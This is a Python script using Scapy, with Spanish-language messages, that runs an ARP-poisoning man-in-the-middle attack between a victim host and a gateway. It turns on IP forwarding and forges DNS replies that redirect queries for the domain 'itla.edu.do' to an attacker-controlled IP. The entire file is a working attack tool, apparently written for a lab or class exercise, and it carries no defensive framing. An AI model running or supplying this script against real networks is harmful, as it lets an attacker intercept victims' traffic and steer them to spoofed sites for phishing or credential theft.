from scapy.all import *
import os
import threading
import time

ip = "20.23.3.35"
url = "itla.edu.do"
ip_victima = "20.23.3.36"
ip_gw = "20.23.3.31"

def arp_poison():
    try:
        mac_vic=getmacbyip(ip_victima)
        mac_gw=getmacbyip(ip_gw)
        
        pkt_vic=Ether(dst=mac_vic)/ARP(op=2, pdst=ip_victima, hwdst=mac_vic, psrc=ip_gw)
        pkt_gw=Ether(dst=mac_gw)/ARP(op=2, pdst=ip_gw, hwdst=mac_gw, psrc=ip_victima)
        
        print("[+]MITM Activo (ARP Spoofing) ...")
        while True:
            sendp(pkt_vic, iface="eth0", verbose=False)
            sendp(pkt_gw, iface="eth0", verbose=False)
            time.sleep(2)
    except Exception as e:
        print(f"[-] Error en ARP Poison: {e}")

def spoof(pkt):
    if pkt.haslayer(DNSQR):
        qname = pkt[DNSQR].qname.decode()
        if url in qname:
            print(f"[!] Redirigiendo {qname} a {ip}")
            
            ans = IP(dst=pkt[IP].src, src=pkt[IP].dst)/UDP(dport=pkt[UDP].sport, sport=pkt[UDP].dport)/DNS(id=pkt[DNS].id, qd=pkt[DNS].qd, aa=1, qr=1, an=DNSRR(rrname=qname, ttl=10, rdata=ip))
            send(ans, iface="eth0", verbose=0)

print(f"[*] Configurando entorno para atacar {url} ...")

os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")

t=threading.Thread(target=arp_poison, daemon=True)
t.start()

try:
    print(f"[*]Escuchando DNS para {url} ...")
    sniff(iface="eth0", filter="udp port 53", prn=spoof, store=0)
except KeyboardInterrupt:
    print("\n[-] Deteniendo ataque ...")
    os.system("echo 0 > /proc/sys/net/ipv4/ip_forward")
